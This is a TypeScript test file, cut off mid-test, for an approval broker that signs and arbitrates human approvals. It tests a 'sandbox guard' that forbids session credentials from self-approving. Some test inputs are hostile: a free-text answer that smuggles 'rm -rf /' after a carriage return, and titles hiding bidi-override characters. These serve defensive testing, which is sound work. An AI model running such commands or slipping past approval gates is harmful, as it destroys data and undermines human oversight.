import { test, expect, describe, afterAll } from "bun:test";
import { Database } from "bun:sqlite";
import { mkdtempSync, readFileSync, realpathSync, writeFileSync } from "node:fs";
import { createHash } from "node:crypto";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { pathToFileURL } from "node:url";
import { startBroker, stopBroker, post, get, approvalListBody, livePid, closeInbox, listInbox, mintMandate, type MandateCredential, type TestBroker, openBrokerDb } from "./_helper.ts";
import { reachedWithin } from "./_bounded-await.ts";
import {
  approvalWaitTimeoutSec,
  buildAuthProof,
  buildInboxProof,
  capVisibly,
  deriveInstanceRef,
  deriveOperatorId,
  deriveTokenId,
  generateCredential,
  INBOX_GATES,
  type ApprovalCredential,
  type InboxGate,
} from "../shared/approval.ts";
import { OPERATOR_INSTANCE_TOKEN, type Approval } from "../shared/types.ts";
import { buildApprovalRequest } from "../desktop/hooks/approval-hook.ts";
import { buildAnswerNotice, buildClosedNotice, isClosedNotice } from "../shared/approval-notice.ts";

const brokers: TestBroker[] = [];
afterAll(async () => {
  for (const b of brokers) await stopBroker(b);
});

interface Operator {
  cred: ApprovalCredential;
  id: string;
}

// Every test acts as its own operator, so rows, tokens, tiles and caps never
// meet across tests and one broker per env serves the whole file. All of them
// are trusted at boot; the trust policy is fixed for the broker's lifetime.
const OPERATOR_POOL_SIZE = 160;
const operatorPool: Operator[] = Array.from({ length: OPERATOR_POOL_SIZE }, () => {
  const cred = generateCredential();
  return { cred, id: deriveOperatorId(cred.publicKey) };
});
let nextOperator = 0;

// One broker per distinct env, started on first use and shared by every test.
const booted = new Map<string, Promise<TestBroker>>();

function boot(env: Record<string, string> = {}): Promise<TestBroker> {
  const key = JSON.stringify(env);
  let started = booted.get(key);
  if (!started) {
    started = startBroker(env, { trustedOperators: operatorPool.map((o) => o.cred.publicKey) }).then((b) => {
      brokers.push(b);
      return b;
    });
    booted.set(key, started);
  }
  return started;
}

/** A fresh trusted operator: a credential plus its self-certifying id. */
function newOperator(): Operator {
  const op = operatorPool[nextOperator++];
  if (!op) throw new Error(`operator pool of ${OPERATOR_POOL_SIZE} exhausted: raise OPERATOR_POOL_SIZE`);
  return op;
}

/** A second trusted operator, for a test that needs two identities. */
function otherOperator(): Operator {
  return newOperator();
}

/** Sign `payload` and POST it — the proof never covers itself. */
async function signedPost<T>(
  b: TestBroker,
  path: string,
  payload: Record<string, unknown>,
  signer: { cred: ApprovalCredential; operator_id: string; kind?: "operator" | "session"; token_id?: string }
): Promise<{ status: number; body: T }> {
  const kind = signer.kind ?? "operator";
  const body = {
    // project_key is set before the spread so it lands inside the signed
    // payload, while a test can still override it through the spread that
    // follows.
    // A field appended after signing would fail with a bad-signature 401 rather
    // than the intended 400.
    project_key: DEFAULT_PROJECT_KEY,
    ...payload,
    public_key: signer.cred.publicKey,
  } as Record<string, unknown>;
  // Passing `{ project_key: undefined }` is how a test asks for a body with NO
  // project_key at all, which is the case the mandatory-field refusal exists
  // for. Deleting rather than leaving `undefined`: the key has to be absent
  // from the object that gets CANONICALISED for the signature, not merely
  // absent from its JSON rendering, or the proof and the received body would
  // disagree and the test would measure a 401 instead of the 400 it means to.
  if (body.project_key === undefined) delete body.project_key;
  const auth = buildAuthProof(signer.cred.privateKey, body, {
    kind,
    operator_id: signer.operator_id,
    token_id: signer.token_id,
  });
  return post<T>(`${b.url}${path}`, { ...body, auth });
}

/** Matches addApproval's default origin.project_key below (card 4df14b5b). */
const DEFAULT_PROJECT_KEY = "github.com/vocsap/koryphaios";

async function addApproval(
  b: TestBroker,
  op: { cred: ApprovalCredential; id: string },
  overrides: Record<string, unknown> = {}
): Promise<Approval> {
  const res = await signedPost<{ approval: Approval }>(
    b,
    "/approval/add",
    {
      kind: "permission",
      title: "Run tests",
      question: "Allow `npm test`?",
      options: ["Yes", "No"],
      origin: { host: "bureau", project_key: DEFAULT_PROJECT_KEY },
      ...overrides,
    },
    { cred: op.cred, operator_id: op.id }
  );
  expect(res.status).toBe(200);
  return res.body.approval;
}

describe("approval lifecycle", () => {
  test("add parks a pending approval and echoes a public projection", async () => {
    const b = await boot();
    const op = newOperator();
    const approval = await addApproval(b, op);

    expect(approval.status).toBe("pending");
    expect(approval.operator_id).toBe(op.id);
    expect(approval.options).toEqual(["Yes", "No"]);
    expect(approval.origin.host).toBe("bureau");
    // Hostile input #2: nothing token-ish or process-ish may cross the wire.
    const wire = JSON.stringify(approval);
    expect(wire).not.toContain("instance_token");
    expect(wire).not.toContain("from_token");
    expect(wire).not.toContain("pid");
  });

  test("a title or question hiding a bidi override is served raw and carries its text_flags", async () => {
    const b = await boot();
    const op = newOperator();
    const rlo = String.fromCodePoint(0x202e);
    const zwsp = String.fromCodePoint(0x200b);
    const c1 = String.fromCodePoint(0x85);

    const bidi = await addApproval(b, op, { title: `Bash: ls ${rlo}`, question: `echo ${rlo}x` });
    expect(bidi.title).toBe(`Bash: ls ${rlo}`);
    expect(bidi.question).toBe(`echo ${rlo}x`);
    expect(bidi.text_flags).toEqual(["bidi"]);

    const mixed = await addApproval(b, op, { title: `a${c1}b`, question: `c${zwsp}d${rlo}` });
    expect(mixed.text_flags, "fixed order, one entry per class").toEqual(["bidi", "control", "invisible"]);

    const option = await addApproval(b, op, { kind: "question", options: [`Yes ${rlo}`, "No"] });
    expect(option.options, "the option is stored as written").toEqual([`Yes ${rlo}`, "No"]);
    expect(option.text_flags, "an option hiding a bidi override flags the row").toEqual(["bidi"]);

    const clean = await addApproval(b, op, { question: "Allow `npm test`?\nthen\tmore" });
    expect(clean.text_flags, "LF and TAB are layout, not a flag").toEqual([]);
  });

  test("a row stored with a hidden character is flagged again when listed", async () => {
    const b = await boot();
    const op = newOperator();
    const rlo = String.fromCodePoint(0x202e);
    const added = await addApproval(b, op, { question: `echo ${rlo}x` });
    const listed = await signedPost<{ approvals: Approval[] }>(
      b,
      "/approval/list",
      approvalListBody(DEFAULT_PROJECT_KEY),
      { cred: op.cred, operator_id: op.id }
    );
    expect(listed.status).toBe(200);
    expect(listed.body.approvals.find((a) => a.id === added.id)?.text_flags).toEqual(["bidi"]);
  });

  test("a recommended marker is remapped past the empty options, stored, and projected by add and list; absent and null mean none", async () => {
    const b = await boot();
    const op = newOperator();
    const picked = await addApproval(b, op, { kind: "question", options: ["", "A", "  ", "B"], recommended: 3 });
    expect(picked.options).toEqual(["A", "B"]);
    expect(picked.recommended, "the raw index 3 names B, now at stored index 1").toBe(1);
    const twins = await addApproval(b, op, { kind: "question", options: ["", "X", "X"], recommended: 2 });
    expect(twins.options).toEqual(["X", "X"]);
    expect(twins.recommended, "the second identical label keeps its own position").toBe(1);
    const first = await addApproval(b, op, { kind: "question", options: ["A", "B"], recommended: 0 });
    expect(first.recommended, "zero is a marker, not an absent one").toBe(0);
    const none = await addApproval(b, op, { kind: "question", options: ["A", "B"] });
    const nulled = await addApproval(b, op, { kind: "question", options: ["A", "B"], recommended: null });
    expect([none.recommended, nulled.recommended]).toEqual([null, null]);

    const listed = await signedPost<{ approvals: Approval[] }>(b, "/approval/list", approvalListBody(DEFAULT_PROJECT_KEY), {
      cred: op.cred,
      operator_id: op.id,
    });
    expect(listed.body.approvals.find((a) => a.id === picked.id)?.recommended).toBe(1);
    const db = openBrokerDb(b.dbPath, { readonly: true });
    const stored = db.query("SELECT recommended_option FROM pending_approvals WHERE id = ?").get(picked.id);
    db.close();
    expect(stored, "the column holds the remapped index").toEqual({ recommended_option: 1 });
  });

  test("a stored marker outside its options is read as none, with a trace naming the row", async () => {
    const b = await boot();
    const op = newOperator();
    const logPath = join(b.tmpDir, "logs", "broker.log");
    for (const bad of [9, -1, 1.5]) {
      const row = await addApproval(b, op, { kind: "question", options: ["A", "B"], recommended: 1 });
      const db = openBrokerDb(b.dbPath);
      db.run("UPDATE pending_approvals SET recommended_option = ? WHERE id = ?", [bad, row.id]);
      db.close();

      const listed = await signedPost<{ approvals: Approval[] }>(b, "/approval/list", approvalListBody(DEFAULT_PROJECT_KEY), {
        cred: op.cred,
        operator_id: op.id,
      });
      expect(listed.body.approvals.find((a) => a.id === row.id)?.recommended, `stored ${bad}`).toBeNull();
      const line = `approval ${row.id}: recommended_option ${bad} is outside its 2 options, read as none`;
      const deadline = Date.now() + 2000;
      let traced = false;
      while (!traced && Date.now() < deadline) {
        traced = readFileSync(logPath, "utf8").includes(line);
        if (!traced) await Bun.sleep(50);
      }
      expect(traced, `a trace for stored ${bad}`).toBe(true);
    }
  });

  test("a recommended marker that names no kept option is refused with its reason, and nothing is stored", async () => {
    const b = await boot();
    const op = newOperator();
    const signer = { cred: op.cred, operator_id: op.id };
    const count = async () =>
      (await signedPost<{ approvals: Approval[] }>(b, "/approval/list", approvalListBody(DEFAULT_PROJECT_KEY), signer)).body.approvals.length;
    const before = await count();
    const cases: Array<[string, Record<string, unknown>, string]> = [
      ["a string index", { options: ["A", "B"], recommended: "1" }, "recommended must be an integer index into options"],
      ["a fractional index", { options: ["A", "B"], recommended: 1.5 }, "recommended must be an integer index into options"],
      ["a boolean", { options: ["A", "B"], recommended: true }, "recommended must be an integer index into options"],
      ["a negative index", { options: ["A", "B"], recommended: -1 }, "recommended must be between 0 and 1"],
      ["an index equal to the option count", { options: ["A", "B"], recommended: 2 }, "recommended must be between 0 and 1"],
      ["an empty option", { options: ["", "A"], recommended: 0 }, "recommended points to an empty option"],
      ["no options", { options: [], recommended: 0 }, "recommended needs options"],
      ["a permission", { kind: "permission", options: ["Allow", "Deny"], recommended: 0 }, "recommended belongs to kind question"],
      ["a plan", { kind: "plan", options: ["Go", "Stop"], recommended: 0 }, "recommended belongs to kind question"],
    ];
    for (const [label, over, reason] of cases) {
      const res = await signedPost<{ error?: string }>(
        b,
        "/approval/add",
        { kind: "question", title: "Q", question: "Which?", origin: { host: "bureau", project_key: DEFAULT_PROJECT_KEY }, ...over },
        signer
      );
      expect(res.status, label).toBe(400);
      expect(res.body.error, label).toContain(reason);
    }
    expect(await count(), "no refused marker stored a row").toBe(before);
  });

  test("a permission's danger list is normalised, served, flagged for hidden characters and listed again", async () => {
    const b = await boot();
    const op = newOperator();
    const rlo = String.fromCodePoint(0x202e);
    const bel = String.fromCodePoint(0x07);

    const plain = await addApproval(b, op);
    expect(plain.danger, "a row with no danger reads as an empty list").toEqual([]);

    const added = await addApproval(b, op, {
      danger: [
        { id: "kory/rm-rf", source: "kory", message: `  Deletes files${bel} recursively${rlo}  ` },
        { id: "repo/drop-table", source: "repo", message: "x".repeat(500) },
      ],
    });
    expect(added.danger[0], "controls stripped, the bidi character kept for the reveal").toEqual({
      id: "kory/rm-rf",
      source: "kory",
      message: `Deletes files recursively${rlo}`,
    });
    expect(added.danger[1]?.message.length, "a long message is cut").toBeLessThanOrEqual(200);

    const edge = await addApproval(b, op, {
      danger: [
        ...Array.from({ length: 7 }, (_, i) => ({ id: `user/r${i}`, source: "user", message: "m" })),
        { id: "user/last", source: "user", message: "y".repeat(200) },
      ],
    });
    expect(edge.danger.length, "eight entries are accepted").toBe(8);
    expect(edge.danger[7]?.message, "a message of exactly 200 characters is kept whole").toBe("y".repeat(200));
    expect(added.text_flags, "a hidden character in a danger message flags the row").toEqual(["bidi"]);

    const listed = await signedPost<{ approvals: Approval[] }>(
      b,
      "/approval/list",
      approvalListBody(DEFAULT_PROJECT_KEY),
      { cred: op.cred, operator_id: op.id }
    );
    expect(listed.body.approvals.find((a) => a.id === added.id)?.danger).toEqual(added.danger);
  });

  const refusedDangers: Array<[string, Record<string, unknown>]> = [
    ["a non-array", { danger: "x" }],
    ["nine entries", { danger: Array.from({ length: 9 }, () => ({ id: "kory/a", source: "kory", message: "m" })) }],
    ["a null entry", { danger: [null] }],
    ["an unknown key", { danger: [{ id: "kory/a", source: "kory", message: "m", pattern: ".*" }] }],
    ["an id outside the three sources", { danger: [{ id: "evil/a", source: "evil", message: "m" }] }],
    ["an id with an upper-case letter", { danger: [{ id: "kory/Rm", source: "kory", message: "m" }] }],
    ["an id longer than a rule id", { danger: [{ id: `kory/${"a".repeat(80)}`, source: "kory", message: "m" }] }],
    ["a source that is not the id prefix", { danger: [{ id: "kory/a", source: "user", message: "m" }] }],
    ["a message that is not a string", { danger: [{ id: "kory/a", source: "kory", message: 7 }] }],
    ["a danger on a question", { kind: "question", danger: [{ id: "kory/a", source: "kory", message: "m" }] }],
  ];
  for (const [name, body] of refusedDangers) {
    test(`${name} in danger is refused whole and nothing is stored`, async () => {
      const b = await boot();
      const op = newOperator();
      const res = await signedPost<{ error: string }>(
        b,
        "/approval/add",
        { kind: "permission", title: "Run tests", question: "Allow?", options: [], origin: { host: "bureau", project_key: DEFAULT_PROJECT_KEY }, ...body },
        { cred: op.cred, operator_id: op.id }
      );
      expect(res.status).toBe(400);
      const listed = await signedPost<{ approvals: Approval[] }>(
        b,
        "/approval/list",
        approvalListBody(DEFAULT_PROJECT_KEY),
        { cred: op.cred, operator_id: op.id }
      );
      expect(listed.body.approvals).toEqual([]);
    });
  }

  test("claim settles it and records who won", async () => {
    const b = await boot();
    const op = newOperator();
    const approval = await addApproval(b, op);

    const res = await signedPost<{ approval: Approval }>(
      b,
      "/approval/claim",
      { id: approval.id, via: "deck", answer_kind: "allow" },
      { cred: op.cred, operator_id: op.id }
    );
    expect(res.status).toBe(200);
    expect(res.body.approval.status).toBe("answered");
    expect(res.body.approval.answered_via).toBe("deck");
    expect(res.body.approval.answered_at).toBeTruthy();
  });

  test("an approval whose notification expired is settled by the Deck or the Avatar, never by a phone gateway", async () => {
    const b = await boot();
    const op = newOperator();
    const signer = { cred: op.cred, operator_id: op.id };
    const expire = (id: string): void => {
      const db = openBrokerDb(b.dbPath);
      db.run("UPDATE pending_approvals SET status = 'expired_notif' WHERE id = ?", [id]);
      db.close();
    };
    const fromPhone = await addApproval(b, op);
    expire(fromPhone.id);
    const phone = await signedPost(b, "/approval/claim", { id: fromPhone.id, via: "telegram", answer_kind: "allow" }, signer);
    expect(phone.status, "a gateway's notification is the one that expired").toBe(409);

    const fromAvatar = await addApproval(b, op);
    expire(fromAvatar.id);
    const avatar = await signedPost<{ approval: Approval }>(
      b,
      "/approval/claim",
      { id: fromAvatar.id, via: "avatar", answer_kind: "deny" },
      signer
    );
    expect(avatar.status).toBe(200);
    expect([avatar.body.approval.status, avatar.body.approval.answered_via]).toEqual(["answered", "avatar"]);
  });

  test("THE arbiter contract: the second claim gets 409", async () => {
    const b = await boot();
    const op = newOperator();
    const approval = await addApproval(b, op);
    const signer = { cred: op.cred, operator_id: op.id };

    const first = await signedPost(
      b,
      "/approval/claim",
      { id: approval.id, via: "deck", answer_kind: "allow" },
      signer
    );
    const second = await signedPost<{ error: string }>(
      b,
      "/approval/claim",
      { id: approval.id, via: "telegram", answer_kind: "deny" },
      signer
    );
    expect(first.status).toBe(200);
    expect(second.status).toBe(409);
    expect(second.body.error).toBe("already-settled");
  });

  test("concurrent claims: exactly one wins", async () => {
    const b = await boot();
    const op = newOperator();
    const approval = await addApproval(b, op);
    const signer = { cred: op.cred, operator_id: op.id };

    const results = await Promise.all(
      (["deck", "telegram", "discord", "ntfy"] as const).map((via) =>
        signedPost(b, "/approval/claim", { id: approval.id, via, answer_kind: "allow" }, signer)
      )
    );
    expect(results.filter((r) => r.status === 200)).toHaveLength(1);
    expect(results.filter((r) => r.status === 409)).toHaveLength(3);
  });

  test("a free-text answer is flattened before storage (PTY safety)", async () => {
    const b = await boot();
    const op = newOperator();
    const approval = await addApproval(b, op, { kind: "question" });

    const res = await signedPost<{ approval: Approval }>(
      b,
      "/approval/claim",
      {
        id: approval.id,
        via: "telegram",
        answer_kind: "text",
        answer_text: "use option 2\rrm -rf /",
      },
      { cred: op.cred, operator_id: op.id }
    );
    expect(res.status).toBe(200);
    expect(res.body.approval.answer_text).toBe("use option 2 rm -rf /");
    expect(res.body.approval.answer_text).not.toContain("\r");
  });

  test("a text answer without text is refused", async () => {
    const b = await boot();
    const op = newOperator();
    const approval = await addApproval(b, op);
    const res = await signedPost(
      b,
      "/approval/claim",
      { id: approval.id, via: "deck", answer_kind: "text" },
      { cred: op.cred, operator_id: op.id }
    );
    expect(res.status).toBe(400);
  });
});

describe("long poll (/approval/wait)", () => {
  test("returns as soon as a claim lands", async () => {
    const b = await boot();
    const op = newOperator();
    const approval = await addApproval(b, op);
    const signer = { cred: op.cred, operator_id: op.id };

    const started = Date.now();
    const waiting = signedPost<{ approval?: Approval }>(
      b,
      "/approval/wait",
      { id: approval.id, timeout_sec: 30 },
      signer
    );
    // Give the long poll time to actually park before settling it.
    await Bun.sleep(150);
    await signedPost(b, "/approval/claim", { id: approval.id, via: "deck", answer_kind: "deny" }, signer);

    const res = await waiting;
    expect(res.status).toBe(200);
    expect(res.body.approval?.status).toBe("answered");
    expect(res.body.approval?.answer_kind).toBe("deny");
    // It must have been woken, not polled to completion.
    expect(Date.now() - started).toBeLessThan(10_000);
  });

  test("returns pending:true at timeout, leaving the approval untouched", async () => {
    const b = await boot();
    const op = newOperator();
    const approval = await addApproval(b, op);

    const res = await signedPost<{ pending?: boolean }>(
      b,
      "/approval/wait",
      { id: approval.id, timeout_sec: 1 },
      { cred: op.cred, operator_id: op.id }
    );
    expect(res.status).toBe(200);
    expect(res.body.pending).toBe(true);

    const list = await signedPost<{ approvals: Approval[] }>(
      b,
      "/approval/list",
      approvalListBody(DEFAULT_PROJECT_KEY),
      { cred: op.cred, operator_id: op.id }
    );
    expect(list.body.approvals[0]?.status).toBe("pending");
  });

  test("an already-settled approval returns immediately", async () => {
    const b = await boot();
    const op = newOperator();
    const approval = await addApproval(b, op);
    const signer = { cred: op.cred, operator_id: op.id };
    await signedPost(b, "/approval/claim", { id: approval.id, via: "deck", answer_kind: "allow" }, signer);

    const res = await signedPost<{ approval?: Approval }>(
      b,
      "/approval/wait",
      { id: approval.id, timeout_sec: 30 },
      signer
    );
    expect(res.body.approval?.status).toBe("answered");
  });
});

describe("operator compartmentalisation", () => {
  test("operator B can neither see nor claim operator A's approval", async () => {
    const a = newOperator();
    const other = otherOperator();
    const b = await boot();
    const approval = await addApproval(b, a);

    const list = await signedPost<{ approvals: Approval[] }>(
      b,
      "/approval/list",
      approvalListBody(DEFAULT_PROJECT_KEY),
      { cred: other.cred, operator_id: other.id }
    );
    expect(list.status).toBe(200);
    expect(list.body.approvals).toHaveLength(0);

    const claim = await signedPost(
      b,
      "/approval/claim",
      { id: approval.id, via: "deck", answer_kind: "allow" },
      { cred: other.cred, operator_id: other.id }
    );
    // 404, not 403: never confirm that another operator's approval exists.
    expect(claim.status).toBe(404);

    const wait = await signedPost(
      b,
      "/approval/wait",
      { id: approval.id, timeout_sec: 1 },
      { cred: other.cred, operator_id: other.id }
    );
    expect(wait.status).toBe(404);
  });

  test("the same identity from two machines shares its approvals", async () => {
    // The multi-PC case: PC#2 enrolled with the same credential.
    const b = await boot();
    const op = newOperator();
    await addApproval(b, op, { origin: { host: "bureau" }, project_key: "p" });
    await addApproval(b, op, { origin: { host: "portable" }, project_key: "p" });

    const list = await signedPost<{ approvals: Approval[] }>(
      b,
      "/approval/list",
      approvalListBody("p"),
      { cred: op.cred, operator_id: op.id }
    );
    expect(list.body.approvals).toHaveLength(2);
    expect(new Set(list.body.approvals.map((a) => a.origin.host))).toEqual(
      new Set(["bureau", "portable"])
    );
  });
});

// Card 4df14b5b: two Deck windows on two different repos were sharing the
// same operator_id and therefore the same Courrier, because project_key was
// write-only -- accepted on /approval/add, never demanded by /approval/list.
describe("project scoping (card 4df14b5b)", () => {
  // NOT a red-then-green proof of this card's fix by itself: the broker
  // already filtered correctly on project_key WHEN a caller supplied one --
  // that half of handleApprovalList predates this card and was never broken.
  // Kept as a regression guard for the mechanism the fix now depends on
  // (fetchPendingApprovals/fetchUndeliveredVerdicts always supplying it).
  test("two project_keys under the SAME operator do not see each other's approvals", async () => {
    const b = await boot();
    const op = newOperator();
    const a = await addApproval(b, op, { origin: { host: "bureau" }, project_key: "repo-a" });
    const c = await addApproval(b, op, { origin: { host: "bureau" }, project_key: "repo-b" });

    const listA = await signedPost<{ approvals: Approval[] }>(
      b,
      "/approval/list",
      approvalListBody("repo-a"),
      { cred: op.cred, operator_id: op.id }
    );
    expect(listA.body.approvals.map((x) => x.id)).toEqual([a.id]);

    const listB = await signedPost<{ approvals: Approval[] }>(
      b,
      "/approval/list",
      approvalListBody("repo-b"),
      { cred: op.cred, operator_id: op.id }
    );
    expect(listB.body.approvals.map((x) => x.id)).toEqual([c.id]);
  });

  test("a request without project_key is refused, not silently unioned across projects", async () => {
    const b = await boot();
    const op = newOperator();
    // Card 1def56da: the project of a NEW approval comes from the credential,
    // not from `origin.project_key` in the body -- that field was the defect,
    // since the party being filtered declared the dimension it was filtered on.
    // For an operator credential the declaration is the top-level `project_key`,
    // which is legitimate (the operator is the trusted party) and mandatory.
    await addApproval(b, op, { project_key: "repo-a" });
    await addApproval(b, op, { project_key: "repo-b" });

    const missing = await signedPost<{ error: string }>(
      b,
      "/approval/list",
      { project_key: undefined },
      { cred: op.cred, operator_id: op.id }
    );
    expect(missing.status).toBe(400);
    expect(missing.body.error).toBe("project_key is required");

    const empty = await signedPost<{ error: string }>(
      b,
      "/approval/list",
      { project_key: "" },
      { cred: op.cred, operator_id: op.id }
    );
    expect(empty.status).toBe(400);
    expect(empty.body.error).toBe("project_key is required");
  });
});

describe("authentication", () => {
  test("an unsigned request is refused", async () => {
    const b = await boot();
    const res = await post(`${b.url}/approval/add`, {
      kind: "permission",
      title: "t",
      question: "q",
    });
    expect(res.status).toBe(401);
  });

  test("a tampered payload invalidates the signature", async () => {
    const b = await boot();
    const op = newOperator();
    const body = { kind: "permission", title: "ok", question: "q", public_key: op.cred.publicKey };
    const auth = buildAuthProof(op.cred.privateKey, body, {
      kind: "operator",
      operator_id: op.id,
    });
    const res = await post(`${b.url}/approval/add`, { ...body, title: "tampered", auth });
    expect(res.status).toBe(401);
  });

  test("a captured proof cannot be replayed (B8)", async () => {
    const b = await boot();
    const op = newOperator();
    const body = {
      kind: "permission",
      title: "replay me",
      question: "q",
      // Card 1def56da: mandatory for an operator credential, and it must be in
      // the object BEFORE buildAuthProof below -- the proof covers the body
      // minus its own `auth`, so a field appended afterwards produces a 401
      // bad-signature and this test would measure the wrong refusal.
      project_key: DEFAULT_PROJECT_KEY,
      public_key: op.cred.publicKey,
    };
    const auth = buildAuthProof(op.cred.privateKey, body, {
      kind: "operator",
      operator_id: op.id,
    });
    const first = await post(`${b.url}/approval/add`, { ...body, auth });
    const replay = await post<{ error: string }>(`${b.url}/approval/add`, { ...body, auth });
    expect(first.status).toBe(200);
    expect(replay.status).toBe(401);
    expect(replay.body.error).toBe("replayed-proof");
  });

  test("an operator proof may not replace its trusted key material", async () => {
    const b = await boot();
    const op = newOperator();
    const other = generateCredential();
    const body = {
      kind: "permission",
      title: "t",
      question: "q",
      project_key: DEFAULT_PROJECT_KEY,
      public_key: other.publicKey,
    };
    const auth = buildAuthProof(op.cred.privateKey, body, { kind: "operator", operator_id: op.id });
    const res = await post<{ error: string }>(`${b.url}/approval/add`, { ...body, auth });
    expect(res.status).toBe(403);
    expect(res.body.error).toBe("operator-key-mismatch");
  });
});

describe("session tokens (PLAN §6.8 — the sandbox guard)", () => {
  async function mintSession(
    b: TestBroker,
    op: { cred: ApprovalCredential; id: string },
    sessionRef: string
  ): Promise<{ cred: ApprovalCredential; token_id: string }> {
    const cred = generateCredential();
    const res = await signedPost<{ token_id: string }>(
      b,
      "/approval/token-mint",
      { session_public_key: cred.publicKey, session_ref: sessionRef },
      { cred: op.cred, operator_id: op.id }
    );
    expect(res.status).toBe(200);
    expect(res.body.token_id).toBe(deriveTokenId(cred.publicKey));
    return { cred, token_id: res.body.token_id };
  }

  test("a session credential can add for its own session", async () => {
    const b = await boot();
    const op = newOperator();
    const session = await mintSession(b, op, "tile-1");

    const res = await signedPost<{ approval: Approval }>(
      b,
      "/approval/add",
      { kind: "permission", title: "Bash", question: "Allow rm?", session_ref: "tile-1" },
      { cred: session.cred, operator_id: op.id, kind: "session", token_id: session.token_id }
    );
    expect(res.status).toBe(200);
    expect(res.body.approval.origin.session_ref).toBe("tile-1");
  });

  test("a session credential may NEVER claim — the escape guard", async () => {
    const b = await boot();
    const op = newOperator();
    const session = await mintSession(b, op, "tile-1");
    const approval = await addApproval(b, op);

    const res = await signedPost<{ error: string }>(
      b,
      "/approval/claim",
      { id: approval.id, via: "deck", answer_kind: "allow" },
      { cred: session.cred, operator_id: op.id, kind: "session", token_id: session.token_id }
    );
    expect(res.status).toBe(403);
    expect(res.body.error).toContain("may not claim");
  });

  test("a session credential cannot list the operator's approvals nor mint tokens", async () => {
    const b = await boot();
    const op = newOperator();
    const session = await mintSession(b, op, "tile-1");
    const signer = {
      cred: session.cred,
      operator_id: op.id,
      kind: "session" as const,
      token_id: session.token_id,
    };
    await addApproval(b, op);

    expect((await signedPost(b, "/approval/list", {}, signer)).status).toBe(403);
    expect(
      (await signedPost(b, "/approval/token-mint", { session_public_key: "x", session_ref: "y" }, signer))
        .status
    ).toBe(403);
  });

  test("a session credential cannot impersonate another session_ref", async () => {
    const b = await boot();
    const op = newOperator();
    const session = await mintSession(b, op, "tile-1");

    const res = await signedPost(
      b,
      "/approval/add",
      { kind: "permission", title: "t", question: "q", session_ref: "tile-2" },
      { cred: session.cred, operator_id: op.id, kind: "session", token_id: session.token_id }
    );
    expect(res.status).toBe(403);
  });

  test("a session credential cannot wait on another session's approval", async () => {
    const b = await boot();
    const op = newOperator();
    const session = await mintSession(b, op, "tile-1");
    const foreign = await addApproval(b, op, { session_ref: "tile-2" });

    const res = await signedPost(
      b,
      "/approval/wait",
      { id: foreign.id, timeout_sec: 1 },
      { cred: session.cred, operator_id: op.id, kind: "session", token_id: session.token_id }
    );
    expect(res.status).toBe(404);
  });

  test("a revoked session credential is refused", async () => {
    const b = await boot();
    const op = newOperator();
    const session = await mintSession(b, op, "tile-1");

    const revoke = await signedPost<{ revoked: number }>(
      b,
      "/approval/token-revoke",
      { session_ref: "tile-1" },
      { cred: op.cred, operator_id: op.id }
    );
    expect(revoke.body.revoked).toBe(1);

    const res = await signedPost(
      b,
      "/approval/add",
      { kind: "permission", title: "t", question: "q" },
      { cred: session.cred, operator_id: op.id, kind: "session", token_id: session.token_id }
    );
    expect(res.status).toBe(401);
  });
});

describe("session token renewal", () => {
  async function mintSessionToken(
    b: TestBroker,
    op: { cred: ApprovalCredential; id: string },
    cred: ApprovalCredential,
    sessionRef: string,
    projectKey = DEFAULT_PROJECT_KEY
  ): Promise<{ token_id: string; expires_at: string; capabilities?: { renew_only?: boolean } }> {
    const res = await signedPost<{ token_id: string; expires_at: string; capabilities?: { renew_only?: boolean } }>(
      b,
      "/approval/token-mint",
      { session_public_key: cred.publicKey, session_ref: sessionRef, project_key: projectKey },
      { cred: op.cred, operator_id: op.id }
    );
    expect(res.status).toBe(200);
    return res.body;
  }

  test("renew_only extends the same live token and advertises its capability", async () => {
    const b = await boot();
    const op = newOperator();
    const cred = generateCredential();
    const first = await mintSessionToken(b, op, cred, "renew-live");
    const priorExpiresAt = new Date(Date.now() + 3_600_000).toISOString();
    const seeded = openBrokerDb(b.dbPath);
    seeded.run("UPDATE approval_session_tokens SET expires_at = ? WHERE token_id = ?", [priorExpiresAt, first.token_id]);
    seeded.close();

    const renew = await signedPost<{ token_id: string; expires_at: string; capabilities?: { renew_only?: boolean } }>(
      b,
      "/approval/token-mint",
      { session_public_key: cred.publicKey, session_ref: "renew-live", renew_only: true, ttl_hours: 24 },
      { cred: op.cred, operator_id: op.id }
    );

    expect(renew.status).toBe(200);
    expect(renew.body).toEqual({
      token_id: first.token_id,
      expires_at: expect.any(String),
      capabilities: { renew_only: true }
    });
    expect(Date.parse(renew.body.expires_at)).toBeGreaterThan(Date.parse(priorExpiresAt));
    const db = openBrokerDb(b.dbPath);
    const row = db
      .query("SELECT operator_id, public_key, session_ref, project_key, revoked_at FROM approval_session_tokens WHERE token_id = ?")
      .get(first.token_id) as {
      operator_id: string;
      public_key: string;
      session_ref: string;
      project_key: string;
      revoked_at: string | null;
    };
    db.close();
    expect(row).toEqual({
      operator_id: op.id,
      public_key: cred.publicKey,
      session_ref: "renew-live",
      project_key: DEFAULT_PROJECT_KEY,
      revoked_at: null
    });
  });

  test("renew_only fixes every renewed lease at 24 hours", async () => {
    const b = await boot();
    const op = newOperator();
    // The broker and this test read the clock in two separate processes.
    const SKEW_MS = 5;
    for (const requestedTtlHours of [1, 720]) {
      const cred = generateCredential();
      await mintSessionToken(b, op, cred, `renew-ttl-${requestedTtlHours}`);
      const beforeRenewal = Date.now();
      const renew = await signedPost<{ expires_at: string }>(
        b,
        "/approval/token-mint",
        {
          session_public_key: cred.publicKey,
          session_ref: `renew-ttl-${requestedTtlHours}`,
          renew_only: true,
          ttl_hours: requestedTtlHours
        },
        { cred: op.cred, operator_id: op.id }
      );
      const afterRenewal = Date.now();
      expect(renew.status).toBe(200);
      const expiresAt = Date.parse(renew.body.expires_at);
      expect(expiresAt).toBeGreaterThanOrEqual(beforeRenewal + 24 * 3600_000 - SKEW_MS);
      expect(expiresAt).toBeLessThanOrEqual(afterRenewal + 24 * 3600_000 + SKEW_MS);
    }
  });

  test("renew_only cannot revive a token after its revoke", async () => {
    const b = await boot();
    const op = newOperator();
    const cred = generateCredential();
    const first = await mintSessionToken(b, op, cred, "renew-revoked");
    const firstRenewal = await signedPost<{ token_id: string }>(
      b,
      "/approval/token-mint",
      { session_public_key: cred.publicKey, session_ref: "renew-revoked", renew_only: true },
      { cred: op.cred, operator_id: op.id }
    );
    expect(firstRenewal).toMatchObject({ status: 200, body: { token_id: first.token_id } });
    const revoke = await signedPost<{ revoked: number }>(
      b,
      "/approval/token-revoke",
